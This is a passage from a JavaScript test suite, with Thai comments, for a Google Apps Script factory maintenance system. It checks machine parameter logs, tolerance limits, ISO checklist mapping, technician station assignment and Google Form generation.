  gas.Session = { getScriptTimeZone: () => "Asia/Bangkok" };
  gas.Utilities = { formatDate: (d) => {
    const q = (n) => String(n).padStart(2, "0");
    return `${d.getFullYear()}-${q(d.getMonth() + 1)}-${q(d.getDate())}`;
  } };
  gas.prop_ = () => "PARAM_FILE";
  gas.cfg_ = (k, d) => d;
  gas.requireAuth_ = () => ({ name: "x", role: "LEAD" });
  gas.machines_ = () => [];

  const HEAD = ["Date", "Time", "เครื่องจักร", "สถานะ", "ช่างผู้บันทึก",
                "ZONE 1", "ZONE 2", "MOLD 1", "อุณหภูมิภายนอก", "FEED", "SPEED", "AMP.", ""];
  const DATA = [HEAD,
    ["2026-05-20", 12, "EXT1-80", "หยุดเครื่อง", "ช่างเบิร์ด", 0, 0, 0, 0, 0, 0, 0, ""],
    ["2026-05-21", 7, "EXT3-110", "เดินเครื่องผลิต", "ช่างโฟร์", 195, 209, 200, 28, 30, 18.8, 210, ""],
    ["2026-05-22", 16, "EXT3-110", "เดินเครื่องผลิต", "เบิร์ด", 194, 210, 200, 35, 19.6, 31, 207.1, ""]];
  const UV = [["Date", "Time", "เครื่องจักร", "สถานะ", "ช่างผู้บันทึก", "UV 1"],
    ["2026-05-22", 7, "UV2", "เดินเครื่องผลิต", "เดชา", 160]];
  const STD = [["machine", "param", "std", "tol"], ["EXT3-110", "ZONE 1", 195, 5]];

  const mk = (rows, name) => ({
    getLastRow: () => rows.length, getLastColumn: () => rows[0].length, getName: () => name,
    getDataRange: () => ({ getValues: () => rows.map((r) => r.slice()) }),
    getRange: () => ({ getValues: () => [rows[0].slice()] }),
  });
  gas.paramSS_ = () => ({
    getName: () => "EXT Condition data",
    getSheetByName: (n) => null,                       // ไม่มีชีต Machines เลย
    getSheets: () => [mk(DATA, "Data"), mk(UV, "Data UV"),
                      mk(STD, "Std.parameter"), mk([["x"], ["y"]], "Chart")],
  });

  // ── อ่านทุกชีตบันทึก ไม่ใช่ชีตเดียว ──
  const sheets = gas.paramLogSheets_().map((x) => x.getName());
  assert.strictEqual(J(sheets), J(["Data", "Data UV"]),
    "ต้องอ่านชีตบันทึกทุกชีต และต้องไม่เอาชีตพิกัด/กราฟมาด้วย");

  const logs = gas.paramLogs_();
  assert.strictEqual(logs.length, 4, "4 แถวจากสองชีตรวมกัน");

  const ext = logs.filter((x) => x.machine === "EXT3-110");
  assert.strictEqual(ext.length, 2);
  // ทรง wide: ทุกคอลัมน์ที่ไม่ใช่ข้อมูลประจำแถว ถือเป็นค่าที่วัด
  assert.strictEqual(ext[0].values["ZONE 1"], 195);
  assert.strictEqual(ext[0].values["AMP."], 210);
  assert.strictEqual(ext[0].operator, "ช่างโฟร์", "ช่างผู้บันทึกต้องอ่านได้ — ใช้วัด KPI ช่างเทคนิคด้วย");
  assert.strictEqual(ext[0].status, "เดินเครื่องผลิต");
  assert.strictEqual(ext[0].round, "7", "ไม่มีคอลัมน์กะ ให้ใช้คอลัมน์เวลาเป็นรอบ");

  // คอลัมน์ประจำแถวต้องไม่หลุดไปเป็นค่าที่วัด ไม่งั้นจะมีพารามิเตอร์ชื่อ "สถานะ" โผล่มา
  ["Date", "Time", "เครื่องจักร", "สถานะ", "ช่างผู้บันทึก", ""].forEach((k) =>
    assert.ok(!(k in ext[0].values), `"${k}" เป็นข้อมูลประจำแถว ไม่ใช่ค่าที่วัด`));

  // ── สร้างนิยามเครื่องจากข้อมูลจริงเมื่อไม่มีชีต Machines ──
  const defs = gas.paramDefs_();
  assert.strictEqual(J(Object.keys(defs).sort()), J(["EXT1-80", "EXT3-110", "UV2"]),
    "รายชื่อเครื่องต้องมาจากคอลัมน์เครื่องจักรของข้อมูลจริง");
  assert.strictEqual(defs["EXT3-110"].derived, true, "ต้องบอกว่านิยามนี้อนุมานมา ไม่ได้ประกาศไว้");
  assert.ok(defs["EXT3-110"].groups[0].fields.some((f) => f.key === "SPEED"));

  /* พิกัดมาจากชีต Std.parameter ของไฟล์ต้นทาง ไม่ใช่เดาเอง
     ช่องที่ไม่มีในชีตนั้นต้องคงไม่ถูกเฝ้า — ดูค่าได้แต่ไม่ตัดสินผ่าน/ไม่ผ่าน */
  assert.strictEqual(J(defs["EXT3-110"].std), J({ "ZONE 1": 195 }),
    "ต้องอ่านพิกัดจากชีต Std.parameter");
  assert.strictEqual(gas.kvTolFor_(defs["EXT3-110"].tol, "ZONE 1"), 5);
  assert.strictEqual(J(defs["EXT1-80"].std), J({}),
    "เครื่องที่ไม่มีแถวในชีตพิกัด ต้องไม่ไปยืมพิกัดของเครื่องอื่น");

  // ZONE 1 = 194 อยู่ใน 195±5 ส่วน ZONE 2 = 210 ไม่มีพิกัด จึงไม่ควรเตือน
  assert.strictEqual(gas.kvCheck_(ext[1].values, defs["EXT3-110"].std,
    defs["EXT3-110"].tol).length, 0, "ค่าอยู่ในพิกัด = ต้องไม่เตือน");
  assert.strictEqual(J(gas.kvCheck_({ "ZONE 1": 201 }, defs["EXT3-110"].std,
    defs["EXT3-110"].tol).map((a) => a.key)), J(["ZONE 1"]), "หลุด 195±5 ต้องเตือน");

  // ── หน้าสถานะต้องเปิดได้ ไม่ใช่ตายทั้งหน้า ──
  const st = gas.apiParamStatus("t");
  assert.strictEqual(st.machines.length, 3);
  const by = {}; st.machines.forEach((m) => { by[m.id] = m; });
  assert.strictEqual(by["EXT1-80"].state, "stop", "สถานะหยุดเครื่องต้องอ่านได้");
  assert.strictEqual(by["EXT3-110"].state, "ok", "ค่าล่าสุดอยู่ในพิกัด");
  assert.strictEqual(by["EXT3-110"].watched, 1, "เฝ้า ZONE 1 ตัวเดียวตามที่ชีตพิกัดมี");
  assert.strictEqual(st.noLimits, false, "มีพิกัดแล้วอย่างน้อยหนึ่งเครื่อง ต้องเลิกขึ้นแถบเตือน");

  /* ชีตพิกัดที่เขียน min/max แทน std/± ก็ต้องใช้ได้ — ฟอร์ม ISO บางใบเขียนแบบนั้น
     เช่น Hoper ของ Hot and Coolmix 3 ที่มีค่า Min/Max ไม่มี ± */
  gas.paramDefsCache_ = null;
  const MM = [["machine", "param", "std", "tol", "min", "max"],
              ["EXT3-110", "SPEED", "", "", 18, 22]];
  const base = gas.paramSS_;
  gas.paramSS_ = () => {
    const ss = base();
    return { getName: ss.getName, getSheetByName: ss.getSheetByName,
             getSheets: () => ss.getSheets().map((s) =>
               s.getName() === "Std.parameter" ? mk(MM, "Std.parameter") : s) };
  };
  const d2 = gas.paramDefs_();
  assert.strictEqual(d2["EXT3-110"].std["SPEED"], 20, "min/max → กึ่งกลางช่วง");
  assert.strictEqual(gas.kvTolFor_(d2["EXT3-110"].tol, "SPEED"), 2, "min/max → ครึ่งช่วง");
  gas.paramSS_ = base;
  gas.paramDefsCache_ = null;
}


/* ═══ เช็คลิสต์พารามิเตอร์ถอดจากฟอร์ม ISO ═══
   ไฟล์ต้นทางมีแต่หัวคอลัมน์ดิบ กลุ่ม/หน่วย/ชนิดช่องอยู่ในฟอร์ม จึงเก็บไว้ที่ชีตของ CMMS เอง */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.Session = { getScriptTimeZone: () => "Asia/Bangkok" };
  gas.Utilities = { formatDate: () => "2026-05-21" };
  gas.prop_ = () => "PARAM_FILE";
  gas.cfg_ = (k, d) => d;
  gas.requireAuth_ = () => ({ name: "x", role: "LEAD" });
  /* สามชื่อของเครื่องเดียวกัน — ทะเบียน / ไฟล์บันทึก / เช็คลิสต์ ISO
     ไม่มีสองที่เขียนเหมือนกันเลย ต้องแปลงทุกฝั่งก่อนเทียบ */
  gas.machines_ = () => [{ name: "Extrusion 3 - 110" }, { name: "UV 2" }];
  gas.aliasMap_ = () => ({
    "ext3-110": "Extrusion 3 - 110",
    "extrusion 110": "Extrusion 3 - 110",
  });

  const HEAD = ["Date", "Time", "เครื่องจักร", "สถานะ", "ช่างผู้บันทึก",
                "ZONE 1", "MOLD 8", "AMP."];
  const DATA = [HEAD,
    ["2026-05-21", 7, "EXT3-110", "เดินเครื่องผลิต", "ช่างโฟร์", 212, 0, 18]];

  // เช็คลิสต์: ZONE 1 ตรงคอลัมน์ · Barrel 2 ไม่มีคอลัมน์ · AMP. ไม่มีในเช็คลิสต์
  const CL = [["เครื่อง", "ฟอร์ม", "รหัสเครื่องจักร", "กลุ่ม", "ลำดับ", "ป้าย", "key",
               "ชนิด", "std", "min", "max", "หน่วย", "tol", "หมายเหตุ"],
    ["Extrusion 110", "FM-MT-12-00", "SM-B4-EX-03", "Screw & Barrel", 1, "zone 1", "barrel1", "num", 200, "", "", "°C", 5, ""],
    ["Extrusion 110", "FM-MT-12-00", "SM-B4-EX-03", "Screw & Barrel", 2, "Barrel 2", "barrel2", "num", 205, "", "", "°C", 5, ""],
    ["Extrusion 110", "FM-MT-12-00", "SM-B4-EX-03", "Mold T-Die", 3, "MOLD 8", "mold8", "na", "", "", "", "", "", ""],
    ["Extrusion 110", "FM-MT-12-00", "SM-B4-EX-03", "Mold T-Die", 4, "Pressure", "pressure", "auto", "", "", "", "Mpa", "", "ปรับอัตโนมัติ"],
    ["Extrusion 110", "FM-MT-12-00", "SM-B4-EX-03", "Roller", 5, "Tension", "tension", "num", "", 160, 180, "N", "", ""],
    // เครื่องที่ยังไม่เคยมีใครบันทึกค่าสักรอบ — ไม่มีแถวไหนในชีตบันทึกเอ่ยถึงเลย
    ["UV 2", "FM-MT-13-00", "SM-B4-UV-02", "Conveyor", 1, "ความถี่สายพาน", "conv_hz", "num", 20, "", "", "Hz", 5, ""],
    ["UV 2", "FM-MT-13-00", "SM-B4-UV-02", "Conveyor", 2, "Power switch", "pw", "onoff", "", "", "", "", "", ""]];

  const mk = (rows, name) => ({
    getLastRow: () => rows.length, getLastColumn: () => rows[0].length, getName: () => name,
    getDataRange: () => ({ getValues: () => rows.map((r) => r.slice()) }),
    getRange: () => ({ getValues: () => [rows[0].slice()] }),
  });
  gas.paramSS_ = () => ({
    getName: () => "EXT Condition data",
    getSheetByName: () => null,
    getSheets: () => [mk(DATA, "Data")],
  });
  gas.ss_ = () => ({ getSheetByName: (n) =>
    n === "เช็คลิสต์พารามิเตอร์" ? mk(CL, n) : null });

  const d = gas.paramDefs_()["EXT3-110"];
  assert.strictEqual(J(d.groups.map((g) => g.group)),
    J(["Screw & Barrel", "Mold T-Die", "Roller", "ไม่อยู่ในเช็คลิสต์"]),
    "กลุ่มต้องเรียงตามฟอร์ม และคอลัมน์ที่ไม่มีในฟอร์มต้องไม่หาย");

  const fl = {};
  d.groups.forEach((g) => g.fields.forEach((f) => { fl[f.label] = f; }));
  assert.strictEqual(fl["zone 1"].key, "ZONE 1", "ป้ายต้องจับคอลัมน์ได้แม้ตัวพิมพ์ไม่ตรง");
  assert.strictEqual(fl["zone 1"].linked, true);
  assert.strictEqual(fl["Barrel 2"].linked, false, "ไม่มีคอลัมน์ในชีตบันทึก = ต้องบอกว่าต้นทางยังไม่เก็บ");
  assert.strictEqual(fl["AMP."].linked, true, "ค่าที่มีจริงแต่ไม่มีในฟอร์ม ห้ามซ่อน");

  // min/max ในเช็คลิสต์ -> กึ่งกลาง ± ครึ่งช่วง
  assert.strictEqual(d.std["tension"], 170);
  assert.strictEqual(gas.kvTolFor_(d.tol, "tension"), 10);
  // ช่อง auto/na ต้องไม่มีพิกัด ไม่งั้นเครื่องดับแล้วอ่านได้ 0 จะเปิดใบแจ้งซ่อมทิ้ง
  assert.strictEqual(d.std["MOLD 8"], undefined);

  const m = gas.apiParamMachine("t", "EXT3-110", 7);
  const by = {};
  m.groups.forEach((g) => g.fields.forEach((f) => { by[f.label] = f; }));
  assert.strictEqual(by["zone 1"].result, "หลุด", "212 หลุด 200±5");
  assert.strictEqual(by["zone 1"].unit, "°C", "หน่วยต้องส่งถึงหน้าเว็บ");
  assert.strictEqual(by["MOLD 8"].result, "ไม่ได้ใช้งาน",
    "เครื่องที่เลิกใช้อ่านได้ 0 ต้องไม่กลายเป็นค่าหลุด");
  assert.strictEqual(by["Pressure"].result, "เครื่องแสดงเอง");
  assert.strictEqual(by["Pressure"].note, "ปรับอัตโนมัติ");
  assert.strictEqual(m.form, "FM-MT-12-00", "รหัสแบบฟอร์ม ISO อ่านจากชีต ห้าม hardcode");

  // ไม่มีชีตเช็คลิสต์ = กลับไปใช้หัวคอลัมน์ดิบเหมือนเดิม ไม่ใช่หน้าว่าง

  /* เครื่องที่อยู่ในเช็คลิสต์แต่ยังไม่มีข้อมูล ต้องขึ้นการ์ดด้วย
     ไม่งั้นงูกินหาง — ไม่มีข้อมูล จึงไม่มีการ์ด จึงไม่มีที่ให้กรอก จึงไม่มีข้อมูลตลอดไป */
  const fresh = gas.paramDefs_()["UV 2"];
  assert.ok(fresh, "\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e17\u0e35\u0e48\u0e22\u0e31\u0e07\u0e44\u0e21\u0e48\u0e40\u0e04\u0e22\u0e21\u0e35\u0e43\u0e04\u0e23\u0e1a\u0e31\u0e19\u0e17\u0e36\u0e01 \u0e01\u0e47\u0e15\u0e49\u0e2d\u0e07\u0e2d\u0e22\u0e39\u0e48\u0e43\u0e19\u0e23\u0e32\u0e22\u0e0a\u0e37\u0e48\u0e2d");
  assert.strictEqual(fresh.code, "SM-B4-UV-02", "รหัสเครื่องจักรของเครื่องที่ยังไม่มีข้อมูล");
  assert.strictEqual(fresh.form, "FM-MT-13-00", "ISO: \u0e15\u0e49\u0e2d\u0e07\u0e2d\u0e49\u0e32\u0e07\u0e23\u0e2b\u0e31\u0e2a\u0e41\u0e1a\u0e1a\u0e1f\u0e2d\u0e23\u0e4c\u0e21\u0e02\u0e2d\u0e07\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e19\u0e31\u0e49\u0e19");
  assert.strictEqual(fresh.std["conv_hz"], 20, "\u0e1e\u0e34\u0e01\u0e31\u0e14\u0e43\u0e19\u0e40\u0e0a\u0e47\u0e04\u0e25\u0e34\u0e2a\u0e15\u0e4c\u0e15\u0e49\u0e2d\u0e07\u0e21\u0e32\u0e14\u0e49\u0e27\u0e22");
  assert.strictEqual(gas.kvTolFor_(fresh.tol, "conv_hz"), 5);
  assert.ok(fresh.groups[0].fields.every((f) => f.linked),
    "\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e43\u0e2b\u0e21\u0e48\u0e44\u0e21\u0e48\u0e44\u0e14\u0e49\u0e23\u0e2d\u0e04\u0e2d\u0e25\u0e31\u0e21\u0e19\u0e4c\u0e08\u0e32\u0e01\u0e44\u0e1f\u0e25\u0e4c\u0e15\u0e49\u0e19\u0e17\u0e32\u0e07 \u0e2b\u0e49\u0e32\u0e21\u0e02\u0e36\u0e49\u0e19\u0e40\u0e2a\u0e49\u0e19\u0e1b\u0e23\u0e30\u0e17\u0e31\u0e49\u0e07\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07");

  // \u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e17\u0e35\u0e48\u0e21\u0e35\u0e02\u0e49\u0e2d\u0e21\u0e39\u0e25\u0e41\u0e25\u0e49\u0e27\u0e15\u0e49\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e42\u0e14\u0e19\u0e2a\u0e23\u0e49\u0e32\u0e07\u0e0b\u0e49\u0e33\u0e40\u0e1b\u0e47\u0e19\u0e2d\u0e35\u0e01\u0e43\u0e1a
  assert.strictEqual(gas.paramDefs_()["EXT3-110"].name, "Extrusion 3 - 110",
    "การ์ดต้องขึ้นชื่อตามทะเบียน ไม่ใช่ชื่อดิบในไฟล์บันทึก");
  assert.strictEqual(gas.paramDefs_()["Extrusion 110"], undefined,
    "EXT3-110 \u0e01\u0e31\u0e1a Extrusion 110 \u0e04\u0e37\u0e2d\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e40\u0e14\u0e35\u0e22\u0e27\u0e01\u0e31\u0e19 \u0e15\u0e49\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e02\u0e36\u0e49\u0e19\u0e2a\u0e2d\u0e07\u0e01\u0e32\u0e23\u0e4c\u0e14");

  const stAll = gas.apiParamStatus("t");
  const uv = stAll.machines.filter((m) => m.id === "UV 2")[0];
  assert.ok(uv, "\u0e2b\u0e19\u0e49\u0e32\u0e2a\u0e16\u0e32\u0e19\u0e30\u0e15\u0e49\u0e2d\u0e07\u0e21\u0e35\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e17\u0e35\u0e48\u0e22\u0e31\u0e07\u0e44\u0e21\u0e48\u0e21\u0e35\u0e02\u0e49\u0e2d\u0e21\u0e39\u0e25\u0e14\u0e49\u0e27\u0e22");
  assert.strictEqual(uv.state, "none", "\u0e22\u0e31\u0e07\u0e44\u0e21\u0e48\u0e21\u0e35\u0e04\u0e48\u0e32 = \u0e22\u0e31\u0e07\u0e44\u0e21\u0e48\u0e15\u0e31\u0e14\u0e2a\u0e34\u0e19\u0e1c\u0e48\u0e32\u0e19/\u0e44\u0e21\u0e48\u0e1c\u0e48\u0e32\u0e19");
  assert.strictEqual(uv.cmms, "UV 2", "\u0e15\u0e49\u0e2d\u0e07\u0e1c\u0e39\u0e01\u0e01\u0e31\u0e1a\u0e17\u0e30\u0e40\u0e1a\u0e35\u0e22\u0e19\u0e44\u0e14\u0e49 \u0e44\u0e21\u0e48\u0e07\u0e31\u0e49\u0e19\u0e40\u0e1b\u0e34\u0e14\u0e43\u0e1a\u0e41\u0e08\u0e49\u0e07\u0e0b\u0e48\u0e2d\u0e21\u0e08\u0e32\u0e01\u0e04\u0e48\u0e32\u0e17\u0e35\u0e48\u0e2b\u0e25\u0e38\u0e14\u0e44\u0e21\u0e48\u0e44\u0e14\u0e49");
  assert.strictEqual(uv.total, 2);
  assert.strictEqual(uv.watched, 1, "\u0e19\u0e31\u0e1a\u0e40\u0e09\u0e1e\u0e32\u0e30\u0e08\u0e38\u0e14\u0e17\u0e35\u0e48\u0e21\u0e35\u0e1e\u0e34\u0e01\u0e31\u0e14 \u0e0a\u0e48\u0e2d\u0e07 on/off \u0e44\u0e21\u0e48\u0e19\u0e31\u0e1a");

  gas.paramDefsCache_ = null;
  gas.ss_ = () => ({ getSheetByName: () => null });
  const bare = gas.paramDefs_()["EXT3-110"];
  assert.strictEqual(bare.groups.length, 1);
  assert.ok(bare.groups[0].fields.some((f) => f.key === "ZONE 1"));
}

/* ═══ ช่างเทคนิคประจำสถานี ═══
   ของจริงแบ่งงานเป็นกลุ่มเครื่องตามสายงาน ไม่ได้แบ่งเป็นรายเครื่องรายคน
     ช่าง Ext -> Extrusion 80/92/110 + Hot and Coolmix 2/3 · ช่าง UV -> UV 2
     ช่าง Cut Slot -> Sloted 1/2 + Tranfer 1/3 · ช่าง XPE -> XPE 1/2 */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);

  // คอลัมน์ใหม่ต้องต่อท้าย ไม่สลับ 9 ช่องแรกที่ Auth.gs ของโปรเจค Stock ใช้ index เดิม
  assert.strictEqual(gas.USERS_HEAD[10], "สถานีประจำ");
  assert.strictEqual(gas.US.STATION, 10, "index ต้องตรงกับตำแหน่งคอลัมน์");
  assert.strictEqual(gas.US.PHOTO, 8, "ห้ามขยับช่องเดิม");
  /* รายชื่อสถานีมาจากช่อง "ผู้ดูแล" ในทะเบียน ไม่ใช่รายชื่อที่พิมพ์ไว้ในโค้ด
     ของเดิมพิมพ์ 'ช่าง Ext' ไว้ แต่ชีตจริงใช้ 'EXT' — สองฝั่งไม่เคยตรงกันเลย */
  gas.machinesCache_ = null;
  gas.machines_ = () => [
    { name: "Extrusion 80", owner: "EXT" },
    { name: "UV 2", owner: "UV" },
    { name: "Extrusion 92", owner: "EXT" },
    { name: "Powder mill", owner: "" },
    { name: "Arm saw", owner: "  " },
  ];
  assert.strictEqual(J(gas.stations_()), J(["EXT", "UV"]),
    "ไม่ซ้ำ ไม่เอาช่องว่าง และเรียงคงที่");
  assert.strictEqual(typeof gas.STATIONS, "undefined",
    "รายชื่อที่พิมพ์ตายไว้ต้องไม่เหลืออยู่ — มันคือต้นเหตุของการฟ้องผิด 18 รายการ");

  gas.readSheet_ = () => [
    { "ชื่อ-นามสกุล": "ช่างชล", "บทบาท": "TECH", "ใช้งาน": "ใช่", "สถานีประจำ": "ช่าง Ext" },
    { "ชื่อ-นามสกุล": "หัวหน้าช่าง", "บทบาท": "LEAD", "ใช้งาน": "ใช่", "สถานีประจำ": "" },
  ];
  const team = gas.team_();
  assert.strictEqual(team[0].station, "ช่าง Ext");
  assert.strictEqual(team[1].station, "", "หัวหน้าไม่ได้ประจำสถานีไหน = ว่าง ไม่ใช่เดาให้");
}

/* ฝั่งหน้าเว็บ: เครื่องของสถานี + ตัวหารของ KPI ช่างเทคนิค */
{
  sandbox.setMachines([
    { name: "Extrusion 80", group: "เครื่องจักรหลัก", owner: "ช่าง Ext" },
    { name: "Extrusion 92", group: "เครื่องจักรหลัก", owner: "ช่าง Ext" },
    { name: "Extrusion 110", group: "เครื่องจักรหลัก", owner: "ช่าง Ext" },
    { name: "UV 2",         group: "เครื่องจักรหลัก", owner: "ช่าง UV" },
    { name: "Sloted 1",     group: "เครื่องจักรรอง",  owner: "ช่าง Cut Slot" },
    { name: "แอร์ออฟฟิศ",    group: "เครื่องใช้ไฟฟ้า", owner: "" },
  ]);
  const { stationMachines, isMyMachine, myStation } = sandbox.fns;

  assert.strictEqual(stationMachines("ช่าง Ext").length, 3);
  assert.strictEqual(stationMachines("ช่าง UV").length, 1);
  assert.strictEqual(stationMachines("").length, 0, "ไม่ระบุสถานี = ไม่ใช่เจ้าของเครื่องทั้งโรงงาน");

  sandbox.setME({ name: "ช่างชล", role: "TECH", station: "ช่าง Ext" });
  assert.strictEqual(myStation(), "ช่าง Ext");
  assert.strictEqual(isMyMachine("Extrusion 92"), true);
  assert.strictEqual(isMyMachine("UV 2"), false, "เครื่องของสถานีอื่นต้องไม่ถูกนับเป็นของเรา");

  // หัวหน้าไม่มีสถานี ต้องไม่กลายเป็นเจ้าของทุกเครื่อง
  sandbox.setME({ name: "หัวหน้าช่าง", role: "LEAD", station: "" });
  assert.strictEqual(myStation(), "");
  assert.strictEqual(isMyMachine("Extrusion 92"), false);
}


/* ═══ ตัวสร้างฟอร์มจากเช็คลิสต์ ═══
   ส่วนที่คิดเองทดสอบได้โดยไม่ต้องแตะ FormApp — ที่เหลือเป็นการเรียก API ตรง ๆ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Forms.gs", "utf8"), gas);

  const num = gas.formItemSpec_({ label: "ZONE 1", type: "num", unit: "\u00b0C", std: 190, tol: 5 });
  assert.strictEqual(num.kind, "text");
  assert.strictEqual(num.number, true);
  assert.ok(num.help.includes("190 \u00b1 5"), "\u0e15\u0e49\u0e2d\u0e07\u0e1a\u0e2d\u0e01\u0e2a\u0e40\u0e1b\u0e04\u0e43\u0e15\u0e49\u0e02\u0e49\u0e2d");
  assert.ok(num.help.includes("\u00b0C"));

  const sw = gas.formItemSpec_({ label: "\u0e2a\u0e27\u0e34\u0e15\u0e0a\u0e4c\u0e14\u0e39\u0e14", type: "onoff" });
  assert.strictEqual(sw.kind, "choice");
  assert.strictEqual(gas.J, undefined);
  assert.strictEqual(sw.choices.join("/"), "ON/OFF");
  assert.strictEqual(sw.number, false, "\u0e0a\u0e48\u0e2d\u0e07\u0e40\u0e1b\u0e34\u0e14\u0e1b\u0e34\u0e14\u0e44\u0e21\u0e48\u0e43\u0e0a\u0e48\u0e15\u0e31\u0e27\u0e40\u0e25\u0e02");

  /* \u0e0a\u0e48\u0e2d\u0e07\u0e17\u0e35\u0e48\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e41\u0e2a\u0e14\u0e07\u0e40\u0e2d\u0e07/\u0e40\u0e25\u0e34\u0e01\u0e43\u0e0a\u0e49 \u0e01\u0e31\u0e1a\u0e0a\u0e48\u0e2d\u0e07\u0e17\u0e35\u0e48\u0e22\u0e31\u0e07\u0e44\u0e21\u0e48\u0e21\u0e35\u0e0a\u0e37\u0e48\u0e2d \u0e15\u0e49\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e01\u0e25\u0e32\u0e22\u0e40\u0e1b\u0e47\u0e19\u0e02\u0e49\u0e2d\u0e16\u0e32\u0e21 */
  assert.strictEqual(gas.formItemSpec_({ label: "RPM", type: "auto" }), null);
  assert.strictEqual(gas.formItemSpec_({ label: "\u0e40\u0e25\u0e34\u0e01\u0e43\u0e0a\u0e49", type: "na" }), null);
  assert.strictEqual(gas.formItemSpec_({ label: "   ", type: "num" }), null,
    "\u0e0a\u0e48\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e21\u0e35\u0e0a\u0e37\u0e48\u0e2d\u0e15\u0e49\u0e2d\u0e07\u0e02\u0e49\u0e32\u0e21 \u0e44\u0e21\u0e48\u0e43\u0e0a\u0e48\u0e2a\u0e23\u0e49\u0e32\u0e07\u0e02\u0e49\u0e2d\u0e40\u0e1b\u0e25\u0e48\u0e32");

  // \u0e2b\u0e31\u0e27\u0e02\u0e49\u0e2d\u0e0b\u0e49\u0e33\u0e01\u0e31\u0e19\u0e15\u0e49\u0e2d\u0e07\u0e41\u0e22\u0e01\u0e44\u0e14\u0e49 \u2014 \u0e2b\u0e31\u0e27\u0e04\u0e2d\u0e25\u0e31\u0e21\u0e19\u0e4c\u0e0b\u0e49\u0e33\u0e04\u0e37\u0e2d\u0e2a\u0e34\u0e48\u0e07\u0e17\u0e35\u0e48\u0e17\u0e33\u0e43\u0e2b\u0e49\u0e44\u0e1f\u0e25\u0e4c\u0e40\u0e0a\u0e47\u0e04\u0e0a\u0e35\u0e15\u0e40\u0e14\u0e34\u0e21\u0e2d\u0e48\u0e32\u0e19\u0e22\u0e32\u0e01
  const seen = {};
  assert.strictEqual(gas.formTitle_("\u0e15\u0e39\u0e49 Control", "AMP.", seen), "\u0e15\u0e39\u0e49 Control [AMP.]");
  assert.strictEqual(gas.formTitle_("\u0e15\u0e39\u0e49 Control", "AMP.", seen), "\u0e15\u0e39\u0e49 Control [AMP. 2]");
  assert.strictEqual(gas.formTitle_("\u0e15\u0e39\u0e49 Control", "AMP.", seen), "\u0e15\u0e39\u0e49 Control [AMP. 3]");

  /* \u0e04\u0e48\u0e32\u0e17\u0e35\u0e48\u0e2b\u0e25\u0e38\u0e14\u0e2a\u0e40\u0e1b\u0e04\u0e15\u0e49\u0e2d\u0e07\u0e01\u0e23\u0e2d\u0e01\u0e44\u0e14\u0e49
     \u0e16\u0e49\u0e32\u0e1f\u0e2d\u0e23\u0e4c\u0e21\u0e1a\u0e31\u0e07\u0e04\u0e31\u0e1a\u0e0a\u0e48\u0e27\u0e07 min-max \u0e0a\u0e48\u0e32\u0e07\u0e08\u0e30\u0e01\u0e23\u0e2d\u0e01\u0e44\u0e21\u0e48\u0e1c\u0e48\u0e32\u0e19 \u0e41\u0e25\u0e49\u0e27\u0e44\u0e1b\u0e42\u0e01\u0e2b\u0e01\u0e15\u0e31\u0e27\u0e40\u0e25\u0e02\u0e43\u0e2b\u0e49\u0e1f\u0e2d\u0e23\u0e4c\u0e21\u0e22\u0e2d\u0e21\u0e23\u0e31\u0e1a */
  const src = fs.readFileSync("gas/Forms.gs", "utf8");
  assert.ok(!/requireNumberBetween/.test(src), "\u0e2b\u0e49\u0e32\u0e21\u0e1a\u0e31\u0e07\u0e04\u0e31\u0e1a\u0e0a\u0e48\u0e27\u0e07\u0e04\u0e48\u0e32\u0e43\u0e19\u0e1f\u0e2d\u0e23\u0e4c\u0e21");
  assert.ok(/requireNumber\(\)/.test(src), "\u0e0a\u0e48\u0e2d\u0e07\u0e15\u0e31\u0e27\u0e40\u0e25\u0e02\u0e15\u0e49\u0e2d\u0e07\u0e1a\u0e31\u0e07\u0e04\u0e31\u0e1a\u0e43\u0e2b\u0e49\u0e40\u0e1b\u0e47\u0e19\u0e15\u0e31\u0e27\u0e40\u0e25\u0e02");
}

/* ═══ แยกสามกอง: ผูกฟอร์ม / ไม่ผูก / ถามไม่ได้ ═══
   รอบแรกเขียน catch แล้วโยนทิ้ง ผลคือ log บอก "ไม่เจอฟอร์ม 0 ใบ"
   ทั้งที่ของจริงคือสคริปต์ไม่มีสิทธิ์อ่านฟอร์ม — คนละเรื่องกันคนละทางแก้ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Forms.gs", "utf8"), gas);

  const sh = (name, fn) => ({ getName: () => name, getFormUrl: fn });
  const r = gas.formScanSheets_([
    sh("Cut-Slot", () => "https://docs.google.com/forms/d/AAA/edit"),
    sh("\u0e0a\u0e35\u0e1523", () => null),
    sh("UV", () => { throw new Error("no permission"); }),
  ]);

  assert.strictEqual(r.ok.length, 1);
  assert.strictEqual(r.ok[0].url, "https://docs.google.com/forms/d/AAA/edit");
  assert.strictEqual(J(r.noForm), J(["\u0e0a\u0e35\u0e1523"]));
  assert.strictEqual(r.fail.length, 1, "\u0e0a\u0e35\u0e15\u0e17\u0e35\u0e48\u0e16\u0e32\u0e21\u0e44\u0e21\u0e48\u0e44\u0e14\u0e49\u0e15\u0e49\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e40\u0e07\u0e35\u0e22\u0e1a\u0e2b\u0e32\u0e22");
  assert.ok(r.fail[0].includes("UV") && r.fail[0].includes("no permission"),
    "\u0e15\u0e49\u0e2d\u0e07\u0e1a\u0e2d\u0e01\u0e0a\u0e37\u0e48\u0e2d\u0e0a\u0e35\u0e15\u0e41\u0e25\u0e30\u0e2a\u0e32\u0e40\u0e2b\u0e15\u0e38");
}

